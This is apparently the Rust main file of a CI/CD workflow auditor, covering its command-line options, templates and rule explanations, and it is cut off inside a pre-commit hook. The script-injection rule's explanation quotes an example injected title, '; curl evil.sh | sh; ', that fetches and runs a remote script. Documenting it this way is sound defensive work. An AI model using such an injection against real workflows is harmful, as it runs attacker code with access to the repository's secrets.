mod gitdiff;
mod report;
mod timing;

use clap::Parser;
use pipechecker::baseline::Baseline;
use pipechecker::{
    audit_file, audit_file_with_history, config, discover_workflows, rule_codes, AuditOptions,
    Config, DiscoveryOptions, RunHistory,
};
use report::{FileReport, Format, Style};
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::OnceLock;
use std::{fs, path::Path, process, time::Duration, time::Instant};

/// Run history given with `--run-history`, shared by every audit in this process.
static RUN_HISTORY: OnceLock<RunHistory> = OnceLock::new();
/// True when exactly one file is audited, so a bare-array history may be applied to it.
static SINGLE_FILE: AtomicBool = AtomicBool::new(true);

/// Audit one file, adding the opt-in run-history check (PC025) when a history was supplied for it.
fn audit_one(file: &str, options: AuditOptions) -> pipechecker::Result<pipechecker::AuditResult> {
    if let Some(history) = RUN_HISTORY.get() {
        if let Some(runs) = history.for_file(file, SINGLE_FILE.load(Ordering::Relaxed)) {
            return audit_file_with_history(file, options, runs);
        }
    }
    audit_file(file, options)
}

/// Stop with exit code 2 when the way the tool was called, configured or run is wrong. Exit code 1 is
/// reserved for "the check ran and found a problem".
fn usage_error(msg: impl std::fmt::Display) -> ! {
    eprintln!("pipechecker: {msg}");
    process::exit(2)
}

fn init_from_template(template: Option<String>, force: bool) {
    let tmpl = template.unwrap_or_else(|| {
        eprintln!("Please specify a template: --init --template <node|rust|docker|gitlab-node|python|go|java|circleci>");
        process::exit(1);
    });

    // Templates embedded at compile time — no relative path resolution needed
    let templates: &[(&str, &str)] = &[
        ("node", include_str!("../templates/node.yml")),
        ("rust", include_str!("../templates/rust.yml")),
        ("docker", include_str!("../templates/docker.yml")),
        ("gitlab-node", include_str!("../templates/gitlab-node.yml")),
        ("python", include_str!("../templates/python.yml")),
        ("go", include_str!("../templates/go.yml")),
        ("java", include_str!("../templates/java.yml")),
        ("circleci", include_str!("../templates/circleci.yml")),
    ];

    let (name, content) = templates
        .iter()
        .find(|(n, _)| *n == tmpl)
        .map(|(n, c)| (*n, *c))
        .unwrap_or_else(|| {
            eprintln!("Unknown template: {}", tmpl);
            eprintln!("Available: node, rust, docker, gitlab-node, python, go, java, circleci");
            process::exit(1);
        });

    let dest = if name == "gitlab-node" {
        Path::new(".gitlab-ci.yml").to_path_buf()
    } else if name == "circleci" {
        Path::new(".circleci/config.yml").to_path_buf()
    } else {
        Path::new(".github/workflows").join(format!("{}.yml", name))
    };

    if dest.exists() && !force {
        eprintln!(
            "File {} already exists. Use --force to overwrite.",
            dest.display()
        );
        process::exit(1);
    }

    if let Some(parent) = dest.parent() {
        fs::create_dir_all(parent).ok();
    }
    fs::write(&dest, content).expect("Failed to write template file");

    println!("✅ Created {} from template '{}'", dest.display(), name);
    println!("   Run 'pipechecker {}' to validate", dest.display());
}

/// Pick one workflow file from common patterns, for `--fix` when no file is named (a check run
/// looks at every workflow instead). Uses `discover_workflows`, then prefers known filenames.
fn auto_detect_workflow() -> String {
    let files = discover_workflows(Path::new("."), &DiscoveryOptions::default());

    // Try common naming patterns first
    let common_patterns = [
        ".github/workflows/ci.yml",
        ".github/workflows/main.yml",
        ".github/workflows/build.yml",
        ".gitlab-ci.yml",
        ".circleci/config.yml",
    ];

    let chosen = common_patterns
        .iter()
        .find(|p| files.iter().any(|f| f == *p))
        .map(|p| p.to_string())
        .or_else(|| files.first().cloned());

    if let Some(file) = chosen {
        eprintln!("✓ Auto-detected: {}", file);
        if files.len() > 1 {
            eprintln!(
                "  Using 1 of {} workflow files. Name a file to pick another.",
                files.len()
            );
        }
        return file;
    }

    no_workflows_found()
}

/// Tell the user where pipechecker looked, then stop.
fn no_workflows_found() -> ! {
    eprintln!("❌ No workflow files found. Please specify a file:");
    eprintln!("   pipechecker <FILE>");
    eprintln!("\nSearched for:");
    eprintln!("  - .github/workflows/*.yml");
    eprintln!("  - .gitlab-ci.yml");
    eprintln!("  - .circleci/config.yml");
    process::exit(1)
}

/// A path the way a person would type it: `/` separators, no leading `./`.
fn plain(file: &str) -> String {
    let f = file.replace('\\', "/");
    f.strip_prefix("./").unwrap_or(&f).to_string()
}

/// One file to check: where to read it, and the name to show.
struct Target {
    path: String,
    display: String,
}

impl Target {
    fn at(path: &str) -> Target {
        Target {
            path: path.to_string(),
            display: plain(path),
        }
    }
}

/// What a run is going to check.
struct Plan {
    targets: Vec<Target>,
    /// A folder, `--all` or `--diff`: the answer is a list of files, and `ignore:` applies.
    multi: bool,
    /// What to say when there is nothing to check (only `--diff` can get there).
    nothing_to_do: String,
}

/// The workflow files in a project folder, or the YAML files directly in a folder such as `.github/workflows`.
fn files_in_folder(dir: &str) -> Vec<Target> {
    pipechecker::files_in_folder(Path::new(dir))
        .iter()
        .map(|f| Target::at(f))
        .collect()
}

fn plan(cli: &Cli) -> Plan {
    if cli.diff {
        let changed = gitdiff::changed_workflows(cli.diff_branch.as_deref())
            .unwrap_or_else(|e| usage_error(e));
        if !changed.files.is_empty() {
            eprintln!(
                "📁 Checking {} workflow file(s) changed since {}...\n",
                changed.files.len(),
                changed.base
            );
        }
        return Plan {
            targets: changed
                .files
                .iter()
                .map(|f| Target {
                    path: changed.root.join(f).to_string_lossy().into_owned(),
                    display: f.clone(),
                })
                .collect(),
            multi: true,
            nothing_to_do: format!("No workflow files changed since {}", changed.base),
        };
    }

    // One named file is checked alone. A folder, `--all`, or no argument at all checks every workflow.
    if let Some(file) = cli
        .file
        .as_deref()
        .filter(|f| !cli.all && !Path::new(f).is_dir())
    {
        return Plan {
            targets: vec![Target::at(file)],
            multi: false,
            nothing_to_do: String::new(),
        };
    }

    let dir = cli
        .file
        .as_deref()
        .filter(|f| Path::new(f).is_dir())
        .unwrap_or(".");
    let targets = files_in_folder(dir);
    if targets.is_empty() {
        if cli.file.is_none() {
            no_workflows_found();
        }
        eprintln!("❌ No workflow files found in {}", plain(dir));
        process::exit(1);
    }
    if cli.verbose {
        eprintln!("📄 Discovered {} workflow file(s)", targets.len());
        for t in &targets {
            eprintln!("   - {}", t.display);
        }
        eprintln!();
    }
    eprintln!("Checking {} workflow file(s)...\n", targets.len());
    Plan {
        targets,
        multi: true,
        nothing_to_do: String::new(),
    }
}

/// Print detailed explanation for a rule code.
fn explain_rule(code: &str) {
    let explanations: &[(&str, &str, &str)] = &[
        (
            rule_codes::EMPTY_PIPELINE,
            "Pipeline has no jobs defined",
            "Every CI/CD pipeline must define at least one job. An empty pipeline \
             will fail immediately when triggered. Add a 'jobs:' block with at \
             least one job entry.",
        ),
        (
            rule_codes::DUPLICATE_JOB_ID,
            "Duplicate job ID",
            "Each job in a pipeline must have a unique identifier. Duplicate IDs \
             cause ambiguous dependency references and will be rejected by most CI \
             providers. Rename one of the duplicate jobs.",
        ),
        (
            rule_codes::EMPTY_JOB_STEPS,
            "Job has no steps",
            "A job with no steps does no work. This is usually a mistake — either \
             you forgot to add steps, or you should remove the job entirely.",
        ),
        (
            rule_codes::MISSING_DEPENDENCY,
            "Job depends on non-existent job",
            "A job listed in 'needs:' does not exist. This will cause the pipeline \
             to fail at startup. Either add the missing job or remove the dependency.",
        ),
        (
            rule_codes::CIRCULAR_DEPENDENCY,
            "Circular dependency detected",
            "Two or more jobs form a dependency cycle (A needs B, B needs A). \
             The pipeline can never start because each job is waiting for another. \
             Remove one of the edges in the cycle to break it.",
        ),
        (
            rule_codes::HARDCODED_SECRET,
            "Hardcoded secret in env var",
            "An environment variable name or value looks like it contains a secret \
             (API key, token, password). Hardcoded secrets are committed to version \
             control and are a serious security risk. Use '${{ secrets.YOUR_SECRET }}' \
             instead and store the value in your repository's secret settings. \
             Detection uses a small neural network and a tree forest embedded in pipechecker \
             (a multilayer perceptron and gradient-boosted trees over character patterns of \
             the value, trained offline; their scores are averaged) together with \
             exact rules that skip references, numbers, versions and hashes. It also checks \
             action inputs (with:). The score is shown in the message. Turn it off with \
             'ml_secret_detection: false' in .pipecheckerrc.yml to use the original heuristic. \
             See docs/ML_SECRET_DETECTOR.md.",
        ),
        (
            rule_codes::SECRET_REFERENCE,
            "Secret reference in run block",
            "Informational: a step references a secret via '${{ secrets.X }}'. \
             Ensure the secret is configured in your repository or organisation settings. \
             Off by default because it is noise on most projects; turn it on with \
             'PC007: info' under 'rules:' in .pipecheckerrc.yml.",
        ),
        (
            rule_codes::UNDECLARED_ENV_VAR,
            "Undeclared environment variable referenced",
            "A step references '${{ env.X }}' but X is not declared in any 'env:' \
             block at the pipeline, job, or step level. This will expand to an empty \
             string at runtime, which is almost never intentional. Declare the variable \
             in an appropriate 'env:' block.",
        ),
        (
            rule_codes::UNPINNED_ACTION,
            "Unpinned GitHub Action",
            "An action is referenced without a version tag (e.g. 'uses: actions/checkout'). \
             Without a pin, the action can change silently on the next run, breaking \
             your pipeline or introducing security issues. Add '@v4' (or a specific SHA) \
             to pin the version.",
        ),
        (
            rule_codes::DOCKER_LATEST_TAG,
            "Docker image uses :latest tag",
            "Using ':latest' makes builds non-reproducible — the image can change on \
             any push. Pin to a specific version tag (e.g. 'node:24-alpine') to ensure \
             consistent behaviour. Run 'pipechecker --fix' to apply known pinned versions \
             automatically.",
        ),
        (
            rule_codes::MISSING_TIMEOUT,
            "Job has no timeout",
            "A job without a timeout can run indefinitely if it hangs, wasting CI \
             minutes and blocking other runs. Add 'timeout-minutes: 30' (GitHub \
             Actions) or 'timeout: 30m' (GitLab CI) to the job. Reported as Info; use \
             'PC011: warning' under 'rules:' in .pipecheckerrc.yml to make it count \
             with --strict or --ci. CircleCI has no job-level timeout setting, so it \
             is not checked there.",
        ),
        (
            rule_codes::MISSING_TRIGGER,
            "Workflow missing 'on' trigger",
            "A GitHub Actions workflow without an 'on:' block will never be triggered \
             automatically. Add at least one trigger such as 'on: push' or \
             'on: [push, pull_request]'.",
        ),
        (
            rule_codes::MISSING_RUNS_ON,
            "Job missing 'runs-on'",
            "GitHub Actions requires every job to specify where it runs via 'runs-on:' \
             (e.g. 'runs-on: ubuntu-latest'). Without this field the workflow is invalid.",
        ),
        (
            rule_codes::MISSING_PERMISSIONS,
            "Missing permissions declaration",
            "A GitHub Actions job without an explicit 'permissions:' block inherits \
             the repository-level GITHUB_TOKEN permissions, which may be 'write-all' \
             by default. This violates the principle of least privilege and can allow \
             a compromised action to write to your repository. Add a 'permissions:' \
             block to each job (or at the top level) to restrict access. The suggestion \
             names the scopes the job's actions and commands need at least (from a lookup \
             table of what well-known actions require); it is a starting point, not a \
             promise that the job will pass. \
             See: https://docs.github.com/en/actions/security-guides/automatic-token-authentication",
        ),
        (
            rule_codes::INVALID_YAML,
            "Invalid YAML syntax",
            "The file is not valid YAML. Fix syntax errors (unclosed brackets, bad \
             indentation, reserved characters) before running other checks. \
             Tools like 'yamllint' can help locate the exact problem.",
        ),
        (
            rule_codes::CONCURRENCY_CANCEL_MISSING,
            "Concurrency group missing 'cancel-in-progress'",
            "When using 'concurrency:' to limit concurrent workflow runs, it is highly \
             recommended to set 'cancel-in-progress: true'. Without it, new runs will \
             queue up rather than cancelling outdated runs, wasting CI minutes.",
        ),
        (
            rule_codes::CACHE_STATIC_KEY,
            "Cache action uses static key without 'hashFiles'",
            "Using actions/cache with a static string key means the cache is never \
             automatically invalidated when your dependencies change. Include \
             '${{ hashFiles(...) }}' in the key to ensure fresh caches.",
        ),
        (
            rule_codes::ARTIFACT_NO_RETENTION,
            "Upload-artifact missing 'retention-days'",
            "The actions/upload-artifact action retains artifacts for 90 days by default. \
             This quickly consumes repository storage quotas. Add 'retention-days: 7' \
             (or another low number) to save space.",
        ),
        (
            rule_codes::DEPRECATED_ACTION,
            "Deprecated GitHub Actions feature",
            "This workflow uses a deprecated GitHub Actions feature. 'set-output' and \
             'save-state' commands are deprecated — use '$GITHUB_OUTPUT' and \
             '$GITHUB_STATE' environment files instead. Node.js 20 and older are \
             end-of-life — upgrade to node:22 or later. Old action versions (@v1, @v2) \
             may have security vulnerabilities.",
        ),
        (
            rule_codes::EXCESSIVE_TIMEOUT,
            "Excessive job timeout",
            "This job has a timeout exceeding 60 minutes. Excessive timeouts waste CI \
             minutes and may indicate a configuration problem. Consider reducing the \
             timeout or splitting the job into smaller units.",
        ),
        (
            rule_codes::MISSING_CONCURRENCY,
            "Missing concurrency group",
            "This workflow has no 'concurrency:' group. Without concurrency control, \
             multiple runs of the same workflow can execute simultaneously, wasting CI \
             minutes. Add a concurrency group with 'cancel-in-progress: true' to \
             automatically cancel outdated runs.",
        ),
        (
            rule_codes::LARGE_MATRIX_NO_FAILFAST,
            "Large matrix without fail-fast",
            "This matrix strategy has more than 9 combinations without 'fail-fast: false'. \
             A failing job in a large matrix will cancel all other jobs, potentially hiding \
             useful test results. Consider adding 'fail-fast: false' for large matrices.",
        ),
        (
            rule_codes::PR_TARGET_INSECURE,
            "Insecure pull_request_target usage",
            "This workflow uses 'pull_request_target' with 'actions/checkout'. This is a \
             known security vulnerability pattern — pull_request_target runs with write \
             permissions and can leak secrets to attacker-controlled PRs. If you need to \
             check out PR code, use 'pull_request' instead, or carefully restrict the \
             ref: to a fixed branch.",
        ),
        (
            rule_codes::TIMEOUT_TOO_LOOSE,
            "Timeout far longer than observed run times",
            "Opt-in (needs --run-history). The job's timeout-minutes is at least 10x longer than \
             how long this workflow actually runs, so a hung run would waste up to that many runner \
             minutes before stopping. The reference is the 95th-percentile run time for a single \
             unconditional job, and the longest observed run otherwise (a job that runs only on some \
             triggers would look short). Nothing is flagged if any run, cancelled ones included, lasted \
             at least half the timeout. A data-driven check derived from run-history analysis, not a \
             learned model. Produce the history with: gh api -X GET repos/OWNER/REPO/actions/workflows/FILE/runs \
             -f status=completed -f per_page=100 --jq '[.workflow_runs[] | {conclusion, event, \
             attempt: .run_attempt, duration_seconds: ((.updated_at|fromdate) - (.run_started_at|fromdate))}]'",
        ),
        (
            rule_codes::UNKNOWN_KEY,
            "Unknown top-level key",
            "The file has a top-level key this CI system does not define. It is usually a typo \
             (for example 'job:' instead of 'jobs:') or a setting that was moved. Check the \
             spelling against the provider's documentation. Keys that start with '.' are treated as \
             hidden templates and are not reported.",
        ),
        (
            rule_codes::MISSING_KEY,
            "A key this CI system expects is missing",
            "A setting that the provider requires or recommends is absent: 'stages' in GitLab CI, \
             'version' in CircleCI, or an executor for a CircleCI job. Add it, or silence this \
             rule with `PC027: off` in .pipecheckerrc.yml if you rely on the provider's default.",
        ),
        (
            rule_codes::GITLAB_INCLUDE,
            "GitLab include needs a look",
            "A GitLab 'include:' entry points at a local file that does not exist, or at a remote or \
             project file that PipeChecker cannot read from here, so the jobs inside it were not \
             checked. For local includes fix the path; for remote ones make sure the address works \
             in your runner and consider 'allow_failure' for resilience.",
        ),
        (
            rule_codes::SCRIPT_INJECTION,
            "Script injection",
            "A '${{ ... }}' expression that an outsider controls (a pull request or issue title or \
             body, a branch name, a commit message, a comment) is written straight into a 'run:' \
             script or a github-script 'script:'. The value is pasted into the script text before \
             it runs, so a crafted title like \"; curl evil.sh | sh; \" runs commands with the \
             workflow's permissions and secrets. Pass the value through an environment variable \
             ('env: TITLE: ${{ ... }}' and use \"$TITLE\" in the script), which the shell reads as \
             data. Branch and tag names, workflow_dispatch inputs and repository_dispatch payloads \
             are reported at Info level, since setting them needs push or write access. Exact rule; \
             turn it off with `PC029: off` in .pipecheckerrc.yml.",
        ),
    ];

    let upper = code.to_uppercase();
    match explanations.iter().find(|(c, _, _)| *c == upper.as_str()) {
        Some((c, title, detail)) => {
            println!("\n\u{1f4d6} Rule {} — {}\n", c, title);
            println!("{}", detail);
            println!();
        }
        None => {
            eprintln!("Unknown rule code: '{}'", code);
            eprintln!("Known codes: PC001-PC029 (PC024 is retired)");
            process::exit(1);
        }
    }
}

#[derive(Parser)]
#[command(name = "pipechecker")]
#[command(version)]
#[command(args_override_self = true)]
#[command(about = "CI/CD Pipeline Auditor - Catch errors before you push", long_about = None)]
struct Cli {
    /// A pipeline file, or a folder of them such as .github/workflows (checks every workflow in the project if not provided)
    #[arg(value_name = "FILE")]
    file: Option<String>,

    /// Check every workflow in the project (this is also what no argument does)
    #[arg(short, long)]
    all: bool,

    /// Install pre-commit hook
    #[arg(long)]
    install_hook: bool,

    /// Watch for file changes and re-check
    #[arg(short, long)]
    watch: bool,

    /// Automatically fix issues where possible
    #[arg(long)]
    fix: bool,

    /// Preview fixes without writing changes (requires --fix)
    #[arg(long, requires = "fix")]
    fix_dry_run: bool,

    /// Output format: text (default), json, sarif, or github (workflow annotations)
    #[arg(short, long, value_name = "FORMAT")]
    format: Option<String>,

    /// Skip action pinning and Docker image checks
    #[arg(long)]
    no_pinning: bool,

    /// Fail on warnings too (errors always fail)
    #[arg(short, long)]
    strict: bool,

    /// Quiet mode — only show errors
    #[arg(short, long)]
    quiet: bool,

    /// Verbose mode — show detailed diagnostic information
    #[arg(long)]
    verbose: bool,

    /// CI mode — implies --quiet --strict, and JSON output unless --format says otherwise
    #[arg(long)]
    ci: bool,

    /// Check only files changed since base branch (committed or not)
    #[arg(short, long)]
    diff: bool,

    /// Base branch for diff mode (default: the pull request's target, origin/HEAD, main or master)
    #[arg(long, value_name = "BRANCH")]
    diff_branch: Option<String>,

    /// Only fail on findings that are not listed in this baseline file
    #[arg(long, value_name = "FILE")]
    baseline: Option<String>,

    /// Save the current findings as a baseline file, then exit 0
    #[arg(long, value_name = "FILE", conflicts_with = "baseline")]
    write_baseline: Option<String>,

    /// Initialize a new workflow from template
    #[arg(long)]
    init: bool,

    /// Template name (node, rust, docker, gitlab-node, python, go, java, circleci)
    #[arg(long, requires = "init")]
    template: Option<String>,

    /// Force overwrite existing files
    #[arg(long, requires = "init")]
    force: bool,

    /// Skip permissions checks (GitHub Actions only)
    #[arg(long)]
    no_permissions: bool,

    /// Skip schema validation
    #[arg(long)]
    no_schema: bool,

    /// Show detailed explanation for a rule code (e.g. --explain PC005)
    #[arg(long, value_name = "CODE")]
    explain: Option<String>,

    /// Path to a custom config file (overrides auto-detection)
    #[arg(long, value_name = "PATH")]
    config: Option<String>,

    /// JSON file of recent run durations; enables PC025 (timeout far longer than real run times).
    /// An object of workflow file name to runs, or a bare array when auditing a single file.
    #[arg(long, value_name = "PATH")]
    run_history: Option<String>,

    /// Subcommand
    #[command(subcommand)]
    command: Option<Commands>,
}

#[derive(clap::Subcommand)]
enum Commands {
    #[command(about = "Trace named artifact downloads in a GitHub Actions workflow")]
    ArtifactTrace {
        #[arg(value_name = "WORKFLOW")]
        file: std::path::PathBuf,
        #[arg(long, value_enum, default_value = "text", help = "Output format")]
        format: ArtifactTraceFormat,
    },
    #[command(about = "Report sustained slowdowns from local GitHub Actions run history (pilot)")]
    Timing {
        #[arg(
            long,
            value_name = "PATH",
            help = "Version 1 JSON file of completed workflow runs"
        )]
        history: std::path::PathBuf,
        #[arg(long, value_enum, default_value = "text", help = "Output format")]
        format: timing::OutputFormat,
    },
    /// Animated hacker-style terminal dashboard: watch the scan, the job graph and the neural core live
    Hack {
        /// Workflow file to scan (default: workflows found in this folder, then built-in demos)
        file: Option<String>,
    },
    /// Browse findings in the terminal: files, findings and the source around each one
    Tui {
        /// Workflow file or folder to browse (default: workflows found in this folder)
        path: Option<String>,
        /// Baseline file whose findings stay hidden, and where `b` records new ones (default: .pipechecker-baseline.json if it exists)
        #[arg(long, value_name = "FILE")]
        baseline: Option<String>,
    },
    /// Fit a team head for the secret detector from your dashboard verdicts (see docs/ML_SECRET_DETECTOR.md)
    TrainFeedback {
        /// Verdicts saved by the dashboard (default: ~/.pipechecker/feedback.jsonl)
        #[arg(long, value_name = "FILE")]
        file: Option<String>,
        /// Where to write the head; name it in .pipecheckerrc.yml as `ml_user_weights:` (default: .pipechecker/pc006.user.json)
        #[arg(
            long,
            value_name = "FILE",
            default_value = ".pipechecker/pc006.user.json"
        )]
        out: String,
    },
    /// Open the visual dashboard: run PipeChecker on any workflow in your browser, with animations
    Gui {
        /// Port to listen on (0 picks a free one)
        #[arg(short, long, default_value_t = 7878)]
        port: u16,
        /// Folder to look for workflow files in (default: the current folder)
        #[arg(short, long, value_name = "DIR")]
        dir: Option<String>,
        /// Do not open a browser window, only print the address
        #[arg(long)]
        no_open: bool,
        /// Folder made by ml/dashboard/make_library.py. Accepted, but the current dashboard does not show it
        #[arg(long, value_name = "DIR")]
        library: Option<String>,
    },
}

#[derive(Clone, Copy, clap::ValueEnum)]
enum ArtifactTraceFormat {
    Text,
    Json,
}

impl Cli {
    /// Effective quiet setting — true when --quiet or --ci is set
    fn effective_quiet(&self) -> bool {
        self.quiet || self.ci
    }

    /// Effective strict setting — true when --strict or --ci is set
    fn effective_strict(&self) -> bool {
        self.strict || self.ci
    }

    /// How to print: the format asked for, else JSON in --ci mode, else text.
    fn style(&self) -> Style {
        let format = match self.format.as_deref() {
            Some(f) => Format::parse(f).unwrap_or_else(|e| usage_error(e)),
            None if self.ci => Format::Json,
            None => Format::Text,
        };
        Style {
            format,
            quiet: self.effective_quiet(),
            verbose: self.verbose,
        }
    }
}

/// The config file in force, with the command-line switches applied on top.
fn load_config(cli: &Cli) -> Result<Config, String> {
    let mut config = match &cli.config {
        Some(path) => config::try_load_from(path)?,
        None => config::try_load()?,
    };
    if cli.no_permissions {
        config.rules.permissions_check = false;
    }
    if cli.no_schema {
        config.rules.schema_validation = false;
    }
    Ok(config)
}

fn audit_options(cli: &Cli, config: &Config) -> AuditOptions {
    AuditOptions {
        check_docker_images: !cli.no_pinning,
        strict_mode: cli.effective_strict(),
        rules: Some(config.rules),
    }
}

/// What the reports hold right now, as a baseline.
fn record_baseline(reports: &[FileReport]) -> Baseline {
    let mut baseline = Baseline::default();
    for r in reports {
        for issue in &r.result.issues {
            baseline.add(&r.file, issue);
        }
    }
    baseline
}

/// Audit every target and apply, in this order: the rule-code levels from the config file, then the
/// baseline. (Comments in the file itself are applied by the audit.) Returns the reports and whether
/// any file could not be read or parsed.
fn audit_targets(
    plan: &Plan,
    config: &Config,
    options: AuditOptions,
    mut baseline: Option<&mut Baseline>,
    verbose: bool,
) -> (Vec<FileReport>, bool) {
    let mut reports = Vec::new();
    let mut unreadable = false;
    for target in &plan.targets {
        if plan.multi && config.should_ignore(&target.display) {
            continue;
        }
        if verbose {
            eprintln!("📄 Auditing: {}", target.display);
        }
        match audit_one(&target.path, options) {
            Ok(mut result) => {
                config.apply_levels(&mut result.issues);
                let baselined = baseline
                    .as_deref_mut()
                    .map_or(0, |b| b.filter(&target.display, &mut result.issues));
                result.refresh_summary();
                reports.push(FileReport {
                    file: target.display.clone(),
                    result,
                    baselined,
                });
            }
            Err(e) => {
                eprintln!("Error auditing {}: {}", target.display, e);
                unreadable = true;
            }
        }
    }
    (reports, unreadable)
}

/// `pipechecker train-feedback`: read the saved verdicts, fit the head, write it only if it is safe.
fn train_feedback(file: Option<&str>, out: &str) {
    use pipechecker::auditors::user_head;
    let path = file
        .map(std::path::PathBuf::from)
        .or_else(pipechecker::gui_ops::feedback_path)
        .unwrap_or_else(|| usage_error("no home folder: pass --file".to_string()));
    let text = std::fs::read_to_string(&path)
        .unwrap_or_else(|e| usage_error(format!("{}: {e}", path.display())));
    let (labels, skipped) = user_head::read_labels(&text);
    println!(
        "{} verdicts read from {} ({skipped} skipped: other feature layout or damaged)",
        labels.len(),
        path.display()
    );
    match user_head::train(&labels) {
        Ok((head, report)) => {
            println!(
                "on held-out folds of your labels: log-loss {:.3} (shipped detector {:.3}), errors {} (shipped {})",
                report.head_log_loss, report.shipped_log_loss, report.head_errors, report.shipped_errors
            );
            if let Some(dir) = std::path::Path::new(out)
                .parent()
                .filter(|d| !d.as_os_str().is_empty())
            {
                std::fs::create_dir_all(dir)
                    .unwrap_or_else(|e| usage_error(format!("{}: {e}", dir.display())));
            }
            let json = serde_json::to_string(&head).expect("head serializes");
            std::fs::write(out, json).unwrap_or_else(|e| usage_error(format!("{out}: {e}")));
            println!(
                "wrote {out} ({} keys). Commit it and add this line to .pipecheckerrc.yml (the path is relative to that file):\n  ml_user_weights: {out}",
                head.keys.len()
            );
        }
        Err(e) => {
            eprintln!("{e}");
            process::exit(1);
        }
    }
}

fn main() {
    let cli = Cli::parse();

    // Handle subcommands first
    if let Some(Commands::Timing { history, format }) = &cli.command {
        timing::run(history, *format).unwrap_or_else(|e| usage_error(e));
        return;
    }
    if let Some(Commands::ArtifactTrace { file, format }) = &cli.command {
        let content = std::fs::read_to_string(file)
            .unwrap_or_else(|e| usage_error(format!("{}: {e}", file.display())));
        let report = pipechecker::artifact_trace::trace(&content)
            .unwrap_or_else(|e| usage_error(format!("{}: {e}", file.display())));
        match format {
            ArtifactTraceFormat::Text => print!("{report}"),
            ArtifactTraceFormat::Json => println!(
                "{}",
                serde_json::to_string_pretty(&report).unwrap_or_else(|e| usage_error(e))
            ),
        }
        return;
    }
    if let Some(Commands::Hack { file }) = &cli.command {
        if let Err(e) = pipechecker::hack::run(file.as_deref()) {
            eprintln!("hack mode error: {e}");
            process::exit(1);
        }
        return;
    }
    if let Some(Commands::Tui { path, baseline }) = &cli.command {
        let baseline = baseline.as_deref().or(cli.baseline.as_deref());
        if let Err(e) = pipechecker::tui::run(path.as_deref(), baseline) {
            eprintln!("tui error: {e}");
            process::exit(1);
        }
        return;
    }
    if let Some(Commands::TrainFeedback { file, out }) = &cli.command {
        train_feedback(file.as_deref(), out);
        return;
    }
    if let Some(Commands::Gui {
        port,
        dir,
        no_open,
        library,
    }) = &cli.command
    {
        let base = std::path::PathBuf::from(dir.clone().unwrap_or_else(|| ".".to_string()));
        // if the port is taken (often an older dashboard still running), try the next ones
        let mut bound = pipechecker::gui::Server::bind(*port, base.clone());
        let mut tried = *port;
        while *port != 0
            && matches!(&bound, Err(e) if e.kind() == std::io::ErrorKind::AddrInUse)
            && tried < port.saturating_add(20)
        {
            tried += 1;
            bound = pipechecker::gui::Server::bind(tried, base.clone());
        }
        match bound {
            Ok(server) => {
                let server = server.with_library(library.as_ref().map(std::path::PathBuf::from));
                let url = format!("http://127.0.0.1:{}", server.addr().port());
                if tried != *port {
                    println!(
                        "Port {port} is busy (an older dashboard may still be running), using {tried} instead."
                    );
                }
                println!("PipeChecker dashboard: {url}");
                println!("It only listens on this computer. Press Ctrl+C to stop.");
                if !*no_open {
                    pipechecker::gui::open_browser(&url);
                }
                server.run();
            }
            Err(e) => {
                eprintln!("Could not start the dashboard on port {port}: {e}");
                process::exit(1);
            }
        }
        return;
    }
    // Handle --explain before anything else — no file needed
    if let Some(ref code) = cli.explain {
        explain_rule(code);
        return;
    }

    if cli.init {
        init_from_template(cli.template, cli.force);
        return;
    }

    if cli.install_hook {
        install_git_hook();
        return;
    }

    if cli.watch {
        watch_mode(&cli);
        return;
    }

    if cli.fix {
        println!("🔧 Auto-fix mode\n");

        let file = cli.file.clone().unwrap_or_else(auto_detect_workflow);

        match pipechecker::fix::fix_file(&file, cli.fix_dry_run) {
            Ok(result) => {
                if result.fixed == 0 {
                    println!("✅ No fixable issues found in {}", file);
                    println!("   All actions are already pinned or use local references");
                } else {
                    if cli.fix_dry_run {
                        println!(
                            "📋 Dry run — {} issue(s) would be fixed in {}:\n",
                            result.fixed, file
                        );
                    } else {
                        println!("✨ Fixed {} issue(s) in {}:\n", result.fixed, file);
                    }
                    for change in &result.changes {
                        if change.starts_with("  ") {
                            println!("{}", change);
                        }
                    }
                    if cli.fix_dry_run {
                        println!("\n💡 Run without --fix-dry-run to apply these changes.");
                    } else {
                        println!("\n💡 Review the changes and commit them!");
                    }
                }
            }
            Err(e) => {
                eprintln!("❌ Error fixing {}: {}", file, e);
                process::exit(1);
            }
        }
        process::exit(0);
    }

    let config = load_config(&cli).unwrap_or_else(|e| usage_error(e));
    let options = audit_options(&cli, &config);
    let style = cli.style();
    let plan = plan(&cli);

    if let Some(path) = &cli.run_history {
        let history = fs::read_to_string(path)
            .map_err(|e| format!("cannot read {path}: {e}"))
            .and_then(|text| RunHistory::from_json(&text).map_err(|e| e.to_string()));
        match history {
            Ok(h) => {
                if h.is_bare_array() && plan.multi {
                    eprintln!(
                        "--run-history: a bare array applies to one file only. With --all or --diff \
                         use an object of workflow file name to runs."
                    );
                    process::exit(2);
                }
                SINGLE_FILE.store(!plan.multi, Ordering::Relaxed);
                let _ = RUN_HISTORY.set(h);
            }
            Err(e) => {
                eprintln!("--run-history: {e}");
                process::exit(2);
            }
        }
    }

    let mut baseline = cli
        .baseline
        .as_deref()
        .map(|p| Baseline::read(p).unwrap_or_else(|e| usage_error(e)));

    if plan.targets.is_empty() {
        if style.format == Format::Text {
            println!("{}", plan.nothing_to_do);
        } else {
            report::emit(&[], true, &style, Duration::ZERO);
        }
        return;
    }

    let started = Instant::now();
    let (reports, unreadable) =
        audit_targets(&plan, &config, options, baseline.as_mut(), cli.verbose);

    if let Some(path) = &cli.write_baseline {
        let recorded = record_baseline(&reports);
        recorded.write(path).unwrap_or_else(|e| usage_error(e));
        eprintln!(
            "Baseline written to {path}: {} finding(s) in {} file(s). From now on, run with --baseline {path} to fail only on new findings.",
            recorded.total(),
            reports.len()
        );
        process::exit(if unreadable { 1 } else { 0 });
    }

    if reports.is_empty() && !plan.multi {
        // the one file could not be checked: the error is already printed, there is nothing to report
        process::exit(1);
    }

    report::emit(&reports, plan.multi, &style, started.elapsed());

    if cli.verbose && !plan.multi {
        if let Some(r) = reports.first() {
            eprintln!("📊 {}", r.result.summary);
        }
    }

    if unreadable || report::failed(&reports, cli.effective_strict()) {
        process::exit(1);
    }
}

fn install_git_hook() {
    let hook_path = Path::new(".git/hooks/pre-commit");

    if !Path::new(".git").exists() {
        eprintln!("❌ Not a git repository");
        process::exit(1);
    }

    let hook_content = r#"#!/bin/bash
# PipeChecker pre-commit hook

echo "🔍 Checking workflows with pipechecker..."

